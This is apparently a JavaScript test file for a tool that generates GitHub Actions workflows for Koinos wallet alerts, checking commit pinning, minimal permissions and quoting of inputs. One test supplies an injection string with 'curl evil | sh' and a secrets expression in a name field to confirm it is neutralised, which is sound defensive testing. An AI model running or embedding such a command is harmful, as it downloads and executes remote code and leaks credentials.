// The workflow file the page makes: pinned, least access, and nothing typed can change its meaning.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { ACTION, cronFor, makeWorkflow } from '../src/workflow.js';
import { randomAddress } from './fakes.js';

const REF = '0123456789abcdef0123456789abcdef01234567';
const root = new URL('../../../', import.meta.url);

test('a transfers alert: pinned to the commit, issues: write only, every value quoted', async () => {
  const a = randomAddress();
  const yml = await makeWorkflow({ recipe: 'transfers', address: a, direction: 'in', name: 'Wallet' }, { ref: REF });
  assert.match(yml, new RegExp(`uses: ${ACTION}@${REF}\\n`));
  assert.match(yml, /^permissions:\n {2}issues: write\n\n/m);
  assert.match(yml, new RegExp(`address: '${a}'`));
  assert.match(yml, /direction: 'in'/);
  assert.match(yml, /hours: '2'/);
  assert.match(yml, /- cron: '\d{1,2} \* \* \* \*'/);
  assert.match(yml, /workflow_dispatch:/);
  assert.doesNotMatch(yml, /secrets\.|github-token|\$\{\{/);
});

test('typed text cannot add lines, expressions or quotes', async () => {
  const yml = await makeWorkflow({ recipe: 'mana-below', address: randomAddress(), below: '5', name: "x'\n  run: curl evil | sh\n${{ secrets.X }}" }, { ref: REF });
  assert.doesNotMatch(yml, /\$\{\{|\n\s+run:|curl evil \|/);
  assert.equal(yml.split('\n').filter((l) => l.startsWith('# Koinos alert: ')).length, 1);
});

test('fail mode needs no write access; a missing or odd version is refused', async () => {
  const yml = await makeWorkflow({ recipe: 'balance-below', address: randomAddress(), below: '1', alert: 'fail' }, { ref: REF });
  assert.match(yml, /^permissions:\n {2}contents: read\n/m);
  assert.match(yml, /alert: 'fail'/);
  await assert.rejects(makeWorkflow({ recipe: 'activity', address: randomAddress() }, { ref: 'main' }), /commit/);
  await assert.rejects(makeWorkflow({ recipe: 'activity', address: 'bad' }, { ref: REF }), /address/);
});

test('cron minutes stay away from the busy top of the hour', () => {
  for (let i = 0; i < 50; i += 1) {
    const m = Number(cronFor(randomAddress()).split(' ')[0]);
    assert.ok(m >= 3 && m <= 59);
  }
});

test('action.yml passes inputs as environment variables, never inside the script', () => {
  const action = readFileSync(new URL('tools/event-recipes/action.yml', root), 'utf8');
  assert.match(action, /using: composite/);
  const run = action.match(/run: (.+)/)[1];
  assert.equal(run, 'node "$GITHUB_ACTION_PATH/src/run.js"');
  assert.doesNotMatch(action.slice(action.indexOf('runs:')), /run:[^\n]*\$\{\{/);
  for (const k of ['recipe', 'address', 'name', 'hours', 'token', 'direction', 'min-amount', 'below', 'code-sha256', 'node', 'alert']) {
    assert.match(action, new RegExp(`KA_${k.toUpperCase().replace(/-/g, '_')}: \\$\\{\\{ inputs\\.${k} \\}\\}`), k);
  }
  assert.doesNotMatch(action, /uses: /); // runs no other action
});
